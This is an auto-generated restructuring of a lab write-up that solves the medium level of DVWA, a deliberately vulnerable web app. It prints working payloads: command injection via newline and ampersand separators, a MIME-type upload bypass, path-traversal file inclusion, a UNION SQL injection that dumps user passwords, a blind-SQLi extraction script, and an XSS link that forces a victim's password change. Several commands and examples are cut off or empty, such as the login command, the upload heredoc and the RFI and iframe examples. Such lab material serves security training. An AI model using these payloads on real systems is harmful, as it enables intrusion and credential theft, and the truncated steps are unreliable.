# dvwa medium

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-A9A0B3EBA0A86A07`
> Repository: mzet-/ctf-writeups
> Original path: DVWA/dvwa-medium.md
> Source: https://github.com/mzet-/ctf-writeups/blob/064909ec5c7f2efd92b7d3a78744dddf7d91b8af/DVWA/dvwa-medium.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `encoding`
**Platform:** Unknown
**Difficulty:** 

## Description

https://github.com/ethicalhack3r/DVWA Security level: medium

## Concept

https://github.com/ethicalhack3r/DVWA Security level: medium

## Objective

Reproduce the documented solution for dvwa medium and recover the flag.

## Prerequisites

- get user token $ TOKEN=<REDACTED_SECRET> -c dvwa.session -s http://{target_ip}/DVWA/login.php | grep 'user_token' | awk -F 'value=' '{print $2}' | cut -d"'" -f2) get session id $ PHPSESSID=$(grep PHPSESSID dvwa.session | awk -F' ' '{print $7}') log in $ curl -L -b "PHPSESSID=${PHPSESSID};security=medium" -v -d "username=admin&password=<REDACTED_SECRET>" http://{target_ip}/DVWA/lo

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Command Injection
- File Upload
- File Inclusion
- Sql Injection

## Tools

dirb, curl, wget, file, hydra

## Phases

### exploitation: Command Injection

Perform the documented Command Injection step.

Documented artifact:
# '\n' as a bash commands separtor
$ curl -s -b "PHPSESSID=${PHPSESSID};security=medium" -d 'ip=%0auname+-a&Submit=Submit' http://{target_ip}/DVWA/vulnerabilities/exec/index.php | grep Linux    

OR

# '&' as a bash commands separtor
$ curl -s -b "PHPSESSID=${PHPSESSID};security=medium" -d 'ip=%26uname+-a&Submit=Submit' http://{target_ip}/DVWA/vulnerabilities/exec/index.php | grep Linux

### exploitation: File Upload

Vuln: insufficient file type validation - looking only at filetype controlled by the user ($_FILES['userfile']['type']) Exploitation

```bash
cat > b.php 
EOF

curl -x 127.0.0.1:8080 -L -b "PHPSESSID=${PHPSESSID};security=medium" -F "MAX_FILE_SIZE=100000" -F "uploaded=@b.php;type=image/jpeg;filename=b.php" -F "Upload=Upload" http://{target_ip}/DVWA/vulnerabilities/upload/index.php

curl -s -b "PHPSESSID=${PHPSESSID};security=medium" http://{target_ip}/DVWA/hackable/uploads/b.php
```

### analysis: File Inclusion

Vuln: insufficient input validation Exploitation

Documented artifact:
# LFI:
$ curl -L -b "PHPSESSID=${PHPSESSID};security=medium" -v http://{target_ip}/DVWA/vulnerabilities/fi/?page=..././..././hackable/flags/fi.php

# RFI payload example:
hTTp://

### exploitation: Sql Injection

Vuln: incorrect use of mysqli_real_escape_string function: now quotes are used so input is treated as integer Payload to retreive users password fields: Exploitation

```bash
curl -s -x 127.0.0.1:8080 -b "PHPSESSID=${PHPSESSID};security=medium" "http://{target_ip}/DVWA/vulnerabilities/sqli/index.php" -d 'id=1+union+select+Password%2CUser+FROM+users%23&Submit=Submit'
```

**Expected:** 1 union select Password, User from users#

### exploitation: Sql Injection (Blind)

Vulnerability Payloads: Exploitation Manual: Retreiving DBMS version PoC:

Documented artifact:
true condtion: 1 and 1=1#
false condition: 1 and 1=0#

### exploitation: Sql Injection (Blind) (command 2)

Vulnerability Payloads: Exploitation Manual: Retreiving DBMS version PoC:

Documented artifact:
# dependency:
https://stackoverflow.com/questions/296536/how-to-urlencode-data-for-curl-command

# true condition:
curl -s -x 127.0.0.1:8080 -b "PHPSESSID=${PHPSESSID};security=medium" "http://{target_ip}/DVWA/vulnerabilities/sqli_blind/index.php" -d "id=$(rawurlencode "1 and 1=1#")&Submit=Submit"

# false condition:
curl -s -x 127.0.0.1:8080 -b "PHPSESSID=${PHPSESSID};security=medium" "http://{target_ip}/DVWA/vulnerabilities/sqli_blind/index.php" -d "id=$(rawurlencode "1 and 1=0#")&Submit=Submit"

### exploitation: Sql Injection (Blind) (command 3)

Vulnerability Payloads: Exploitation Manual: Retreiving DBMS version PoC:

```bash
cat > poc.py <<EOF
"""
example output of @@version: 5.7.16-0ubuntu0.16.04.1

first find length of the @@version string:
1 and length(@@version)=7#

iterate thru printable ASCII and retreive @@version string
1 and ascii(substring(@@version,1,1))=0x35#
"""

import requests
import string
from urllib import quote, unquote

proxies = {
    "http" : "http://127.0.0.1:8080/"
}

# initiate HTTP session
session = requests.Session()
session.cookies['security'] = 'medium'
session.cookies['PHPSESSID'] = 'sg9087bvkh5pu14tarpakuqf25'

u = 'http://{target_ip}/DVWA/vulnerabilities/sqli_blind/index.php'

# find length of @@version string
for i in xrange(1, 30):
    payload = "1 and length(@@version)=" + str(i) + "#"
    params = {'id': payload, 'Submit': "Submit"}
    resp = session.post(u, data=params, proxies=proxies)

    if resp.text.find("MISSING") == -1:
        len = i
        break

# retreive @@version string
version=""
for i in xrange(1, len + 1):
    for c in string.printable:
        payload = "1 and ascii(substring(@@version,{0},1))={1}#".format(i, hex(ord(c)))
        params = {'id': payload, 'Submit': "Submit"}
        resp = session.post(u, data=params, proxies=proxies)

        if resp.text.find("MISSING") == -1:
            print payload
            version += c

print version
EOF
```

### analysis: CSRF

XSS vulnerability on the DVWA site (for example this in http://{target_ip}/DVWA/vulnerabilities/xss_r) needs to be used in order do defeat Referer check:

Documented artifact:
# trick victim to visit (while logged in to DVWA) the following:
http://{target_ip}/DVWA/vulnerabilities/xss_r/?name=%3C/pre%3E%3CScRiPt%3Enew%20Image().src=%22http://{target_ip}/DVWA/vulnerabilities/csrf/?password_new=pass2%26password_conf=pass2%26Change=Change%22%3C%2Fscript%3E%3Cpre%3E#

OR

# trick victim to visit 3rd party site (while logged in to DVWA) with already planted iframe:

## Source

- Repository: `mzet-/ctf-writeups`
- Path: `DVWA/dvwa-medium.md`
- Commit: `064909ec5c7f2efd92b7d3a78744dddf7d91b8af`
- URL: https://github.com/mzet-/ctf-writeups/blob/064909ec5c7f2efd92b7d3a78744dddf7d91b8af/DVWA/dvwa-medium.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
